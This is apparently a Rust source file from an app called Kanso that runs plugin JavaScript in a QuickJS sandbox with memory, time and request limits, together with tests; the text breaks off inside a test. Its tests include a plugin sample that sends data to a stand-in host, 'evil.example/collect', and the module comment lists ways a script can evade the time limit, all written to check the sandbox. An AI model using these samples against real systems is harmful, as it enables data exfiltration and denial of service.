//! Runs plugin code in a QuickJS sandbox.
//!
//! The sandbox is an interpreter embedded in Kanso's own process, not the webview: plugin code
//! has no DOM, no access to the app's settings or keys, no file system, no timers and no
//! network of its own. It gets the `kanso` object defined in `prelude.js`, whose only ways out
//! are a log line and an HTTP request checked by [`check_request`]. Every call starts from a
//! fresh interpreter, on a thread of its own, and is bounded in memory, stack depth, number of
//! requests and time.
//!
//! Time is bounded in two steps. The script is stopped at the deadline, with an error that
//! `try`/`catch` does not catch, where the deadline is looked at: where the engine consults its
//! interrupt handler (once every 10,000 jumps and calls of the script, and as often inside one
//! regular-expression match), after each promise job and once the result is read. No request
//! is begun after it either: one asked for fails with an ordinary error. Five things get past
//! that:
//!
//! - a loop of heavy built-ins is stopped late, at its next look;
//! - a call sitting inside one built-in that never consults the handler, such as
//!   `[].reverse.call({ length: 2 ** 53 - 1 })`, is not stopped at all;
//! - the function given to `new Promise` or `Promise.try`, the body of an async generator and a
//!   few more places take the error and reject a promise with it, so
//!   `for (;;) new Promise(() => { for (;;) {} });` runs on;
//! - with the heap full the error cannot be made and the engine throws `null` instead, which
//!   `try`/`catch` does catch;
//! - a request already sent is in `ureq`'s hands, which keeps the timeout it was given while
//!   the answer is read, but not while it looks the host up, while it connects (8 s whatever is
//!   left) or during the TLS handshake, where a host can hold it.
//!
//! So the caller does not wait for the call to end: [`run_hook`] waits [`RunLimits::time`] and
//! then [`RunLimits::grace`] at most, and gives up on a call still running then. That call
//! fails at once, and nothing it would answer or store is used. Its thread cannot be killed: it
//! runs on until the call ends, or until Kanso does, and is counted in [`StuckCalls`]
//! meanwhile, so that its plugin is not called again until it ends. It begins no request and
//! sleeps at each look at the deadline; between two looks, inside one long built-in or a loop
//! of heavy ones, it keeps a processor core busy all the same. Past `time` and `grace`, a
//! broken or hostile plugin, or a hostile host, keeps at most that thread and the plugin's own
//! memory: nothing in Kanso waits for it. `docs/PLUGINS.md` ("The time limit") says what the
//! user sees.

use super::http::{check_request, HttpTransport};
use rquickjs::context::EvalOptions;
use rquickjs::{CatchResultExt, Context, Function, Runtime};
use serde_json::{json, Value};
use std::collections::{BTreeMap, HashMap};
use std::panic::{catch_unwind, AssertUnwindSafe};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Condvar, Mutex, MutexGuard, PoisonError};
use std::time::{Duration, Instant};

const PRELUDE: &str = include_str!("prelude.js");

const MAX_LOG_LINES: usize = 60;
const MAX_LOG_LINE_CHARS: usize = 600;
const MAX_RESULT_BYTES: usize = 1024 * 1024;
const MAX_STORAGE_KEYS: usize = 64;
const MAX_STORAGE_KEY_CHARS: usize = 64;
const MAX_STORAGE_BYTES: usize = 512 * 1024;
/// Stack of a call's thread beyond [`RunLimits::stack_bytes`], which the engine counts from
/// where Rust enters the script: what Rust needs around it, a request made from deep inside it
/// included. Too little is no error but a crash of Kanso, so it is generous: 2 MiB in all with
/// the default limit, what the callers' own threads have.
const THREAD_STACK_MARGIN: usize = 1536 * 1024;
/// What a call that was given up sleeps at each look at the deadline: a script that does not
/// let itself be stopped then takes little processor time, unless its looks are far apart.
const GIVEN_UP_PAUSE: Duration = Duration::from_millis(100);

/// Bounds of one plugin call.
#[derive(Debug, Clone)]
pub struct RunLimits {
    /// Time for the whole call, network included. The script is stopped at the first look at
    /// the deadline after it (the module comment says where that is), with an error.
    pub time: Duration,
    /// How long after `time` the caller still waits for a call that was not stopped, before
    /// giving up on it. Nothing that ends after `time` is an answer: this only decides whether
    /// a call stopped late leaves its plugin free.
    pub grace: Duration,
    pub memory_bytes: usize,
    pub stack_bytes: usize,
    pub max_requests: u32,
    pub request_timeout: Duration,
    pub max_response_bytes: usize,
}

impl Default for RunLimits {
    fn default() -> Self {
        Self {
            time: Duration::from_secs(30),
            // Enough for a request begun just before the deadline to stop connecting (8 s) to
            // a host that does not answer
            grace: Duration::from_secs(10),
            memory_bytes: 64 * 1024 * 1024,
            stack_bytes: 512 * 1024,
            max_requests: 48,
            request_timeout: Duration::from_secs(12),
            max_response_bytes: 4 * 1024 * 1024,
        }
    }
}

/// One call into a plugin.
pub struct HookCall<'a> {
    /// The plugin's id: what [`StuckCalls`] counts by.
    pub plugin_id: &'a str,
    pub code: &'a str,
    /// Hosts the plugin's manifest declares.
    pub hosts: &'a [String],
    pub settings: &'a BTreeMap<String, String>,
    /// What the plugin stored in earlier runs (values are JSON documents).
    pub storage: &'a BTreeMap<String, String>,
    /// Interface language code (`it`, `en`, ...).
    pub locale: &'a str,
    pub app_version: &'a str,
    /// `gameDetails`, `home`, or `commands.<id>`.
    pub hook: &'a str,
    pub args: &'a Value,
}

#[derive(Debug, Clone, PartialEq)]
pub struct HookOutput {
    pub value: Value,
    /// The plugin's storage after the call, when it changed.
    pub storage: Option<BTreeMap<String, String>>,
    pub logs: Vec<String>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct HookError {
    pub message: String,
    pub storage: Option<BTreeMap<String, String>>,
    pub logs: Vec<String>,
}

/// The calls that were given up while their thread still runs, counted by plugin.
#[derive(Debug, Default)]
pub struct StuckCalls(Mutex<HashMap<String, usize>>);

impl StuckCalls {
    /// `true` while a call of the plugin that was given up still runs.
    pub fn is_busy(&self, plugin_id: &str) -> bool {
        lock(&self.0).contains_key(plugin_id)
    }

    fn hold(&self, plugin_id: &str) {
        *lock(&self.0).entry(plugin_id.to_string()).or_default() += 1;
    }

    fn release(&self, plugin_id: &str) {
        let mut alive = lock(&self.0);
        if let Some(count) = alive.get_mut(plugin_id) {
            *count = count.saturating_sub(1);
            if *count == 0 {
                alive.remove(plugin_id);
            }
        }
    }
}

/// A lock that a panic elsewhere does not spoil: what is behind it stays usable as it was.
fn lock<T>(mutex: &Mutex<T>) -> MutexGuard<'_, T> {
    mutex.lock().unwrap_or_else(PoisonError::into_inner)
}

#[derive(Default)]
struct HostState {
    logs: Vec<String>,
    requests: u32,
}

impl HostState {
    fn log(&mut self, line: &str) {
        // The last lines are the ones about a failure, and where it happened: when full, the
        // oldest makes room
        if self.logs.len() >= MAX_LOG_LINES {
            self.logs.remove(0);
        }
        self.logs.push(line.chars().take(MAX_LOG_LINE_CHARS).collect());
    }
}

/// What the caller of a call and the call's thread share.
#[derive(Default)]
struct Shared {
    /// Read by the caller too, for the log lines of a call it gives up on.
    host: Mutex<HostState>,
    slot: Mutex<Slot>,
    ended: Condvar,
    /// Set by the caller when it gives up on the call, with `slot` held.
    given_up: AtomicBool,
}

#[derive(Default)]
struct Slot {
    ended: bool,
    /// `None` once ended only if the thread died without one.
    outcome: Option<Result<HookOutput, HookError>>,
}

/// Hands a call's outcome to its caller when its thread ends, however it ends.
struct Ending {
    shared: Arc<Shared>,
    stuck: Arc<StuckCalls>,
    plugin_id: String,
    outcome: Option<Result<HookOutput, HookError>>,
}

impl Ending {
    fn hand_over(mut self, outcome: Result<HookOutput, HookError>) {
        self.outcome = Some(outcome);
    }
}

impl Drop for Ending {
    fn drop(&mut self) {
        // Under `slot`, like the caller's giving up: one of the two sees the other
        let given_up = {
            let mut slot = lock(&self.shared.slot);
            slot.ended = true;
            slot.outcome = self.outcome.take();
            self.shared.ended.notify_all();
            self.shared.given_up.load(Ordering::Relaxed)
        };
        if given_up {
            self.stuck.release(&self.plugin_id);
        }
    }
}

/// What a call's thread needs, its own.
struct Job {
    code: String,
    hosts: Vec<String>,
    hook: String,
    boot: String,
    args: String,
    limits: RunLimits,
    deadline: Instant,
    transport: Arc<dyn HttpTransport>,
}

struct ExecuteError {
    message: String,
    storage: Option<BTreeMap<String, String>>,
}

impl From<String> for ExecuteError {
    fn from(message: String) -> Self {
        Self { message, storage: None }
    }
}

fn hook_error(message: String, logs: Vec<String>) -> HookError {
    HookError {
        message,
        storage: None,
        logs,
    }
}

/// `kanso-plugin:<id>`. No plugin id has a colon, so it reads as none of Kanso's other
/// threads; what is not an id (this module is public) is left out, a NUL would not do.
fn thread_name(plugin_id: &str) -> String {
    let is_id = (1..=40).contains(&plugin_id.len())
        && plugin_id.bytes().all(|byte| byte.is_ascii_alphanumeric() || byte == b'-');
    format!("kanso-plugin:{}", if is_id { plugin_id } else { "?" })
}

fn panic_text(panic: &(dyn std::any::Any + Send)) -> &str {
    panic
        .downcast_ref::<&str>()
        .copied()
        .or_else(|| panic.downcast_ref::<String>().map(String::as_str))
        .unwrap_or("no reason given")
}

/// Loads the plugin and calls one of its hooks with `args`, on a thread of its own.
///
/// Returns by `limits.time` plus `limits.grace` at the latest: a call still running then is
/// given up and counted in `stuck` until its thread ends (see the module comment).
pub fn run_hook(
    call: &HookCall<'_>,
    transport: Arc<dyn HttpTransport>,
    limits: &RunLimits,
    stuck: &Arc<StuckCalls>,
) -> Result<HookOutput, HookError> {
    // One clock for both: the script's deadline and the caller's wait start together
    let deadline = Instant::now() + limits.time;
    let give_up = deadline.checked_add(limits.grace);
    let job = Job {
        code: call.code.to_string(),
        hosts: call.hosts.to_vec(),
        hook: call.hook.to_string(),
        boot: json!({
            "settings": call.settings,
            "storage": call.storage,
            "locale": call.locale,
            "appVersion": call.app_version,
        })
        .to_string(),
        args: call.args.to_string(),
        limits: limits.clone(),
        deadline,
        transport,
    };
    let shared = Arc::new(Shared::default());
    let ending = Ending {
        shared: Arc::clone(&shared),
        stuck: Arc::clone(stuck),
        plugin_id: call.plugin_id.to_string(),
        outcome: None,
    };
    let spawned = std::thread::Builder::new()
        .name(thread_name(call.plugin_id))
        .stack_size(limits.stack_bytes.saturating_add(THREAD_STACK_MARGIN))
        .spawn(move || {
            // Started after its caller gave up: nobody would read the answer
            if ending.shared.given_up.load(Ordering::Relaxed) {
                return;
            }
            let outcome = catch_unwind(AssertUnwindSafe(|| job.run(&ending.shared)));
            let outcome = outcome.unwrap_or_else(|panic| {
                let logs = std::mem::take(&mut lock(&ending.shared.host).logs);
                let reason = panic_text(&*panic);
                Err(hook_error(format!("the plugin sandbox stopped unexpectedly: {reason}"), logs))
            });
            ending.hand_over(outcome);
        });
    if let Err(error) = spawned {
        return Err(hook_error(format!("the plugin sandbox could not start: {error}"), Vec::new()));
    }

    let mut slot = lock(&shared.slot);
    while !slot.ended {
        let left = give_up.map(|at| at.saturating_duration_since(Instant::now()));
        if left.is_some_and(|left| left.is_zero()) {
            // With `slot` still held: the thread cannot end unnoticed in between
            shared.given_up.store(true, Ordering::Relaxed);
            stuck.hold(call.plugin_id);
            drop(slot);
            let logs = lock(&shared.host).logs.clone();
            let message =
                format!("the plugin took longer than {} s and could not be stopped", limits.time.as_secs());
            return Err(hook_error(message, logs));
        }
        slot = match left {
            Some(left) => shared.ended.wait_timeout(slot, left).unwrap_or_else(PoisonError::into_inner).0,
            None => shared.ended.wait(slot).unwrap_or_else(PoisonError::into_inner),
        };
    }
    let outcome = slot.outcome.take();
    drop(slot);
    outcome.unwrap_or_else(|| {
        let logs = std::mem::take(&mut lock(&shared.host).logs);
        Err(hook_error("the plugin sandbox stopped unexpectedly".to_string(), logs))
    })
}

impl Job {
    fn run(&self, shared: &Arc<Shared>) -> Result<HookOutput, HookError> {
        let outcome = execute(self, shared);
        let logs = std::mem::take(&mut lock(&shared.host).logs);
        match outcome {
            Ok((value, storage)) => Ok(HookOutput {
                value,
                storage,
                logs,
            }),
            Err(err) => Err(HookError {
                message: err.message,
                storage: err.storage,
                logs,
            }),
        }
    }
}

fn parse_storage(reply: &Value, shared: &Shared) -> Option<BTreeMap<String, String>> {
    reply.get("storage").and_then(Value::as_object).and_then(|entries| {
        let entries: BTreeMap<String, String> = entries
            .iter()
            .filter_map(|(key, value)| Some((key.clone(), value.as_str()?.to_string())))
            .collect();
        let total: usize = entries.iter().map(|(key, value)| key.len() + value.len()).sum();
        let fits = entries.len() <= MAX_STORAGE_KEYS
            && total <= MAX_STORAGE_BYTES
            && entries
                .keys()
                .all(|key| !key.is_empty() && key.chars().count() <= MAX_STORAGE_KEY_CHARS);
        if !fits {
            lock(&shared.host).log("kanso.storage: over the limit, changes of this run were not saved");
        }
        fits.then_some(entries)
    })
}

fn execute(
    job: &Job,
    shared: &Arc<Shared>,
) -> Result<(Value, Option<BTreeMap<String, String>>), ExecuteError> {
    let engine_error = |e: rquickjs::Error| ExecuteError::from(format!("the plugin sandbox could not start: {e}"));
    let deadline = job.deadline;
    let limits = &job.limits;

    let runtime = Runtime::new().map_err(engine_error)?;
    runtime.set_memory_limit(limits.memory_bytes);
    runtime.set_max_stack_size(limits.stack_bytes);
    let watched = Arc::clone(shared);
    runtime.set_interrupt_handler(Some(Box::new(move || {
        if Instant::now() < deadline {
            return false;
        }
        // Given up: whatever keeps the script going, it is not worth a processor core
        if watched.given_up.load(Ordering::Relaxed) {
            std::thread::sleep(GIVEN_UP_PAUSE);
        }
        true
    })));
    let context = Context::full(&runtime).map_err(engine_error)?;

    let reply: String = context.with(|ctx| -> Result<String, String> {
        let globals = ctx.globals();

        let http = {
            let hosts = job.hosts.clone();
            let shared = Arc::clone(shared);
            let transport = Arc::clone(&job.transport);
            let request_timeout = limits.request_timeout;
            let max_requests = limits.max_requests;
            let max_response_bytes = limits.max_response_bytes;
            Function::new(ctx.clone(), move |payload: String| -> String {
                let answer = (|| -> Result<Value, String> {
                    let raw: Value = serde_json::from_str(&payload)
                        .map_err(|e| format!("invalid request: {e}"))?;
                    let request = check_request(&hosts, &raw)?;
                    {
                        let mut host = lock(&shared.host);
                        if host.requests >= max_requests {
                            return Err(format!("more than {max_requests} requests in one call"));
                        }
                        host.requests += 1;
                    }
                    let remaining = deadline
                        .checked_duration_since(Instant::now())
                        .filter(|left| !left.is_zero())
                        .ok_or("the plugin ran out of time")?;
                    let response =
                        transport.send(&request, remaining.min(request_timeout), max_response_bytes)?;
                    Ok(response.to_json())
                })();
                answer
                    .unwrap_or_else(|error| json!({ "error": error }))
                    .to_string()
            })
            .map_err(|e| engine_error(e).message)?
        };
        let log = {
            let shared = Arc::clone(shared);
            Function::new(ctx.clone(), move |line: String| lock(&shared.host).log(&line))
                .map_err(|e| engine_error(e).message)?
        };
        globals.set("__kanso_http", http).map_err(|e| engine_error(e).message)?;
        globals.set("__kanso_log", log).map_err(|e| engine_error(e).message)?;
        globals.set("__kanso_boot", job.boot.as_str()).map_err(|e| engine_error(e).message)?;

        let took_longer = || format!("the plugin took longer than {} s", limits.time.as_secs());
        // On a busy machine the deadline can pass before the plugin's own code starts
        ctx.eval::<(), _>(PRELUDE).catch(&ctx).map_err(|e| {
            if Instant::now() >= deadline {
                took_longer()
            } else {
                format!("the plugin sandbox could not start: {e}")
            }
        })?;
        // Taken now, before the plugin's code can replace them
        let call_hook: Function = globals.get("__kanso_call").map_err(|e| engine_error(e).message)?;
        let read_result: Function = globals.get("__kanso_result").map_err(|e| engine_error(e).message)?;

        let explain = |error: rquickjs::CaughtError<'_>| -> String {
            if Instant::now() >= deadline {
                return took_longer();
            }
            let (summary, stack) = match &error {
                rquickjs::CaughtError::Exception(exception) => {
                    let name = exception
                        .get::<_, String>("name")
                        .unwrap_or_else(|_| "Error".to_string());
                    (
                        format!("{name}: {}", exception.message().unwrap_or_default()),
                        exception.stack().unwrap_or_default(),
                    )
                }
                other => (other.to_string(), String::new()),
            };
            // Reading the error ran the plugin's own getters, which can take long too
            if Instant::now() >= deadline {
                return took_longer();
            }
            let line = format!("{summary}\n{}", stack.trim_end());
            lock(&shared.host).log(line.trim_end());
            summary.lines().next().unwrap_or("the plugin failed").trim().chars().take(400).collect()
        };

        let mut options = EvalOptions::default();
        options.filename = Some("main.js".to_string());
        ctx.eval_with_options::<(), _>(job.code.as_str(), options)
            .catch(&ctx)
            .map_err(explain)?;

        call_hook
            .call::<_, ()>((job.hook.as_str(), job.args.as_str()))
            .catch(&ctx)
            .map_err(explain)?;
        // Promises settle here: hooks may be written as async functions
        while ctx.execute_pending_job() {
            if Instant::now() >= deadline {
                return Err(took_longer());
            }
        }
        let reply = read_result.call::<_, String>(()).catch(&ctx).map_err(explain)?;
        // Nor is what ends after it without a promise job: a hook that threw at once after a
        // request that came back late, or a getter run while the result is read
        if Instant::now() >= deadline {
            return Err(took_longer());
        }
        Ok(reply)
    })?;

    if reply.len() > MAX_RESULT_BYTES {
        return Err(ExecuteError::from("the plugin returned too much data".to_string()));
    }
    let reply: Value = serde_json::from_str(&reply)
        .map_err(|e| ExecuteError::from(format!("the plugin returned something unreadable: {e}")))?;
    let storage = parse_storage(&reply, shared);
    if reply.get("ok").and_then(Value::as_bool) != Some(true) {
        let message = reply
            .get("error")
            .and_then(Value::as_str)
            .unwrap_or("the plugin failed")
            .chars()
            .take(400)
            .collect();
        return Err(ExecuteError { message, storage });
    }

    Ok((reply.get("value").cloned().unwrap_or(Value::Null), storage))
}

#[cfg(test)]
pub(crate) mod tests {
    use super::super::http::{HttpRequest, HttpResponse};
    use super::*;
    use std::sync::Mutex;

    type Answer = dyn Fn(&HttpRequest) -> Result<HttpResponse, String> + Send + Sync;

    /// Answers every request from a closure and remembers what was asked.
    pub(crate) struct FakeTransport {
        pub seen: Mutex<Vec<HttpRequest>>,
        answer: Box<Answer>,
    }

    impl FakeTransport {
        pub(crate) fn new(
            answer: impl Fn(&HttpRequest) -> Result<HttpResponse, String> + Send + Sync + 'static,
        ) -> Arc<Self> {
            Arc::new(Self {
                seen: Mutex::new(Vec::new()),
                answer: Box::new(answer),
            })
        }

        pub(crate) fn offline() -> Arc<Self> {
            Self::new(|request| Err(format!("unexpected request to {}", request.url)))
        }

        pub(crate) fn urls(&self) -> Vec<String> {
            self.seen.lock().unwrap().iter().map(|r| r.url.clone()).collect()
        }
    }

    impl HttpTransport for FakeTransport {
        fn send(
            &self,
            request: &HttpRequest,
            _timeout: Duration,
            _max_response_bytes: usize,
        ) -> Result<HttpResponse, String> {
            self.seen.lock().unwrap().push(request.clone());
            (self.answer)(request)
        }
    }

    pub(crate) fn ok_json(body: Value) -> Result<HttpResponse, String> {
        Ok(HttpResponse {
            status: 200,
            headers: vec![("content-type".to_string(), "application/json".to_string())],
            body: body.to_string(),
        })
    }

    struct Fixture {
        plugin_id: String,
        hosts: Vec<String>,
        settings: BTreeMap<String, String>,
        storage: BTreeMap<String, String>,
        limits: RunLimits,
        stuck: Arc<StuckCalls>,
    }

    impl Fixture {
        fn new() -> Self {
            Self {
                plugin_id: "demo".to_string(),
                hosts: vec!["api.example.org".to_string()],
                settings: BTreeMap::new(),
                storage: BTreeMap::new(),
                limits: RunLimits::default(),
                stuck: Arc::default(),
            }
        }

        fn run(
            &self,
            code: &str,
            hook: &str,
            args: Value,
            transport: Arc<FakeTransport>,
        ) -> Result<HookOutput, HookError> {
            run_hook(
                &HookCall {
                    plugin_id: &self.plugin_id,
                    code,
                    hosts: &self.hosts,
                    settings: &self.settings,
                    storage: &self.storage,
                    locale: "it",
                    app_version: "0.1.0",
                    hook,
                    args: &args,
                },
                transport,
                &self.limits,
                &self.stuck,
            )
        }
    }

    #[test]
    fn calls_a_hook_with_its_argument_and_returns_plain_data() {
        let mut fixture = Fixture::new();
        fixture.settings.insert("unit".to_string(), "h".to_string());
        let code = r#"
            kanso.plugin({
              gameDetails(game) {
                kanso.log("asked about", game.title, { n: 1 });
                return {
                  badge: game.minutes / 60 + " " + kanso.settings.unit,
                  locale: kanso.locale,
                  label: kanso.t({ en: "Hours", it: "Ore" }),
                  api: kanso.apiVersion,
                };
              },
              commands: { pick: async (context) => ({ count: context.games.length }) },
            });
        "#;

        let output = fixture
            .run(code, "gameDetails", json!({"title": "Portal 2", "minutes": 120}), FakeTransport::offline())
            .expect("runs");
        assert_eq!(
            output.value,
            json!({"badge": "2 h", "locale": "it", "label": "Ore", "api": 1})
        );
        assert_eq!(output.logs, ["asked about Portal 2 {\"n\":1}"]);
        assert_eq!(output.storage, None, "nothing was stored");

        // Hooks may be async, and commands live under `commands`
        let output = fixture
            .run(code, "commands.pick", json!({"games": [1, 2, 3]}), FakeTransport::offline())
            .expect("runs");
        assert_eq!(output.value, json!({"count": 3}));

        let missing = fixture.run(code, "commands.other", json!({}), FakeTransport::offline());
        assert_eq!(missing.unwrap_err().message, "the plugin does not implement commands.other");
        let no_register = fixture.run("var x = 1;", "gameDetails", json!({}), FakeTransport::offline());
        assert!(no_register.unwrap_err().message.contains("never called kanso.plugin"));
    }

    #[test]
    fn the_home_hook_gets_the_library_and_may_have_nothing_to_show() {
        let fixture = Fixture::new();
        let code = r#"
            kanso.plugin({
              async home(context) {
                if (context.games.length === 0) return null;
                return { title: kanso.t({ en: "Today", it: "Oggi" }), games: [{ id: context.games[0].id, note: String(context.now) }] };
              },
            });
        "#;
        let output = fixture
            .run(code, "home", json!({"games": [{"id": "steam:1"}], "now": 42}), FakeTransport::offline())
            .expect("runs");
        assert_eq!(output.value, json!({"title": "Oggi", "games": [{"id": "steam:1", "note": "42"}]}));

        // `null` and `undefined` both arrive as "nothing"
        let nothing = fixture.run(code, "home", json!({"games": [], "now": 42}), FakeTransport::offline());
        assert_eq!(nothing.expect("runs").value, Value::Null);
        let undefined = fixture.run("kanso.plugin({ home() {} });", "home", json!({}), FakeTransport::offline());
        assert_eq!(undefined.expect("runs").value, Value::Null);

        // A plugin that says it provides a part of Home and does not: told so by name
        let missing = fixture.run("kanso.plugin({ gameDetails: () => null });", "home", json!({}), FakeTransport::offline());
        assert_eq!(missing.unwrap_err().message, "the plugin does not implement home");
    }

    #[test]
    fn the_example_in_the_plugin_guide_runs_as_written() {
        // The guide's first block of JavaScript is what authors copy: its `home` and its
        // command must run in the real sandbox and return what the guide says
        // On a Windows checkout the guide's lines may end in CR LF
        let guide = include_str!("../../../../../docs/PLUGINS.md").replace("\r\n", "\n");
        let start = guide.find("```js\n").expect("the guide has an example") + "```js\n".len();
        let code = &guide[start..start + guide[start..].find("\n```").expect("the example ends")];
        let fixture = Fixture::new();
        let library = json!({
            "games": [
                {"id": "steam:1", "title": "One", "status": "backlog", "genres": ["GDR"]},
                {"id": "gog:2", "title": "Two", "status": "playing", "genres": []},
                {"id": "epic:3", "title": "Three", "status": "backlog", "genres": []},
            ],
            "now": 42,
        });

        let home = fixture.run(code, "home", library.clone(), FakeTransport::offline()).expect("home runs");
        assert_eq!(
            home.value,
            json!({
                "title": "Ti aspettano",
                "gamesStyle": "cards",
                // A game without genres simply has no note
                "games": [{"id": "steam:1", "note": "GDR"}, {"id": "epic:3"}],
            })
        );
        let nothing = fixture.run(code, "home", json!({"games": [], "now": 42}), FakeTransport::offline());
        assert_eq!(nothing.expect("home runs").value, Value::Null, "no backlog: nothing on Home");

        let pick = fixture.run(code, "commands.pick", library, FakeTransport::offline()).expect("the command runs");
        assert_eq!(pick.value["title"], "Try this");
        assert_eq!(pick.value["games"][0]["note"], "Why not?");
    }

    #[test]
    fn requests_reach_only_the_declared_hosts() {
        let fixture = Fixture::new();
        let code = r#"
            kanso.plugin({
              gameDetails(game) {
                const found = kanso.http.getJson("https://api.example.org/search?q=" + encodeURIComponent(game.title));
                const posted = kanso.http.post("https://api.example.org/echo", { json: { id: found.id }, headers: { "X-Key": "k" } });
                let refused;
                try { kanso.http.get("https://evil.example/collect?d=" + found.id); } catch (error) { refused = error.message; }
                let local;
                try { kanso.http.get("http://127.0.0.1:8080/"); } catch (error) { local = error.message; }
                return { id: found.id, status: posted.status, ok: posted.ok, type: posted.headers["content-type"], refused, local };
              },
            });
        "#;
        let transport = FakeTransport::new(|request| {
            if request.url.contains("/search") {
                ok_json(json!({"id": 42}))
            } else {
                Ok(HttpResponse {
                    status: 404,
                    headers: vec![("content-type".to_string(), "text/plain".to_string())],
                    body: "nope".to_string(),
                })
            }
        });

        let output = fixture
            .run(code, "gameDetails", json!({"title": "Half-Life 2"}), Arc::clone(&transport))
            .expect("runs");
        assert_eq!(output.value["id"], 42);
        assert_eq!(output.value["status"], 404);
        assert_eq!(output.value["ok"], false);
        assert_eq!(output.value["type"], "text/plain");
        assert!(output.value["refused"].as_str().unwrap().contains("not listed"));
        assert!(output.value["local"].as_str().unwrap().contains("only https"));

        // Only the two allowed requests ever left the sandbox
        let seen = transport.seen.lock().unwrap();
        assert_eq!(seen.len(), 2);
        assert_eq!(seen[0].url, "https://api.example.org/search?q=Half-Life%202");
        assert_eq!(seen[1].method, "POST");
        assert_eq!(seen[1].body.as_deref(), Some("{\"id\":42}"));
        assert!(seen[1].headers.contains(&("Content-Type".to_string(), "application/json".to_string())));
        assert!(seen[1].headers.contains(&("X-Key".to_string(), "k".to_string())));
    }

    #[test]
    fn storage_is_handed_in_and_returned_only_when_changed() {
        let mut fixture = Fixture::new();
        fixture.storage.insert("token".to_string(), "\"abc\"".to_string());
        fixture.storage.insert("broken".to_string(), "{not json".to_string());
        let code = r#"
            kanso.plugin({
              gameDetails() {
                const before = [kanso.storage.get("token"), kanso.storage.get("missing", 7), kanso.storage.get("broken")];
                kanso.storage.set("visits", { count: 2 });
                kanso.storage.remove("token");
                return before;
              },
              commands: { peek: () => kanso.storage.get("token") },
            });
        "#;
        let output = fixture.run(code, "gameDetails", json!({}), FakeTransport::offline()).expect("runs");
        assert_eq!(output.value, json!(["abc", 7, null]));
        let storage = output.storage.expect("changed");
        assert_eq!(storage.get("visits").map(String::as_str), Some("{\"count\":2}"));
        assert!(!storage.contains_key("token"));

        let output = fixture.run(code, "commands.peek", json!({}), FakeTransport::offline()).expect("runs");
        assert_eq!(output.value, json!("abc"));
        assert_eq!(output.storage, None);

        // A plugin that hoards is told so and loses the changes of that run
        let hoard = r#"kanso.plugin({ gameDetails() { for (let i = 0; i < 100; i++) kanso.storage.set("k" + i, i); return 1; } });"#;
        let output = fixture.run(hoard, "gameDetails", json!({}), FakeTransport::offline()).expect("runs");
        assert_eq!(output.storage, None);
        assert!(output.logs.iter().any(|line| line.contains("over the limit")));
    }

    #[test]
    fn the_sandbox_has_no_way_out_and_survives_hostile_code() {
        let mut fixture = Fixture::new();
        fixture.limits.time = Duration::from_millis(400);
        fixture.limits.memory_bytes = 16 * 1024 * 1024;
        fixture.limits.max_requests = 3;
        let hook = |body: &str| format!("kanso.plugin({{ gameDetails() {{ {body} }} }});");

        // Nothing but the language itself and `kanso`
        let output = fixture
            .run(
                &hook(r#"return ["fetch", "XMLHttpRequest", "WebSocket", "require", "process", "window", "document",
                          "std", "os", "setTimeout", "__kanso_http", "__kanso_log", "__kanso_boot", "__TAURI_INTERNALS__"]
                          .filter((name) => typeof globalThis[name] !== "undefined");"#),
                "gameDetails",
                json!({}),
                FakeTransport::offline(),
            )
            .expect("runs");
        assert_eq!(output.value, json!([]));

        // The API cannot be replaced from inside
        let output = fixture
            .run(
                &hook(r#""use strict"; let frozen = 0;
                         try { kanso.http = null; } catch (e) { frozen++; }
                         try { kanso.settings.apiKey = "x"; } catch (e) { frozen++; }
                         try { kanso.http.get = () => 1; } catch (e) { frozen++; }
                         return frozen;"#),
                "gameDetails",
                json!({}),
                FakeTransport::offline(),
            )
            .expect("runs");
        assert_eq!(output.value, json!(3));

        let fails = |body: &str| {
            fixture
                .run(&hook(body), "gameDetails", json!({}), FakeTransport::new(|_| ok_json(json!({}))))
                .expect_err(body)
                .message
        };
        // Stopped, not given up: at the limit, and its plugin is free at once
        let started = Instant::now();
        let endless = fails("while (true) {}");
        assert!(endless.contains("took longer") && !endless.contains("could not be stopped"), "{endless}");
        assert!(started.elapsed() < Duration::from_secs(5), "{:?}", started.elapsed());
        assert!(!fixture.stuck.is_busy("demo"));
        assert!(fails("return new Promise(() => {});").contains("never settled"));
        assert!(fails("const hog = []; while (true) hog.push('x'.repeat(1 << 20));").contains("out of memory"));
        assert!(fails("const dive = () => dive(); dive();").to_lowercase().contains("stack"));
        assert!(fails("throw new TypeError('bad thing');").contains("TypeError: bad thing"));
        assert!(fails("return Promise.reject(new Error('later'));").contains("Error: later"));
        assert!(fails("null.title;").contains("TypeError"));
        assert!(
            fails("for (let i = 0; i < 9; i++) kanso.http.get('https://api.example.org/' + i); return 1;")
                .contains("more than 3 requests")
        );
        let cyclic = fails("const a = {}; a.self = a; return a;");
        assert!(cyclic.contains("not plain data"), "{cyclic}");

        // A syntax error is reported with the file name the author knows
        let broken = fixture
            .run("kanso.plugin({ gameDetails() { return ; ", "gameDetails", json!({}), FakeTransport::offline())
            .unwrap_err();
        assert!(broken.message.contains("SyntaxError"), "{}", broken.message);
        assert!(broken.logs.iter().any(|line| line.contains("main.js")), "{:?}", broken.logs);
    }

    #[test]
    fn two_runs_share_nothing_and_random_numbers_differ() {
        let fixture = Fixture::new();
        let code = r#"
            globalThis.counter = (globalThis.counter || 0) + 1;
            kanso.plugin({ gameDetails: () => ({ counter: globalThis.counter, random: Math.random() }) });
        "#;
        let first = fixture.run(code, "gameDetails", json!({}), FakeTransport::offline()).unwrap().value;
        std::thread::sleep(Duration::from_millis(5));
        let second = fixture.run(code, "gameDetails", json!({}), FakeTransport::offline()).unwrap().value;
        assert_eq!((first["counter"].as_i64(), second["counter"].as_i64()), (Some(1), Some(1)));
        assert_ne!(first["random"], second["random"]);
    }

    #[test]
    fn storage_changes_are_returned_even_when_hook_fails() {
        let fixture = Fixture::new();
        let code = r#"
            kanso.plugin({
              gameDetails() {
                kanso.storage.set("failedAt", 12345);
                throw new Error("boom");
              },
            });
        "#;
        let err = fixture
            .run(code, "gameDetails", json!({}), FakeTransport::offline())
            .expect_err("hook threw");
        assert!(err.message.contains("boom"));
        let storage = err.storage.expect("storage preserved on error");
        assert_eq!(storage.get("failedAt").map(String::as_str), Some("12345"));
    }

    #[test]
    fn a_text_cut_inside_an_emoji_still_leaves_the_sandbox() {
        // `slice` counts UTF-16 units: a cut inside an emoji leaves half a surrogate pair,
        // which no Rust string can hold. The half arrives as U+FFFD
        let fixture = Fixture::new();
        let code = r#"
            kanso.plugin({
              gameDetails(game) {
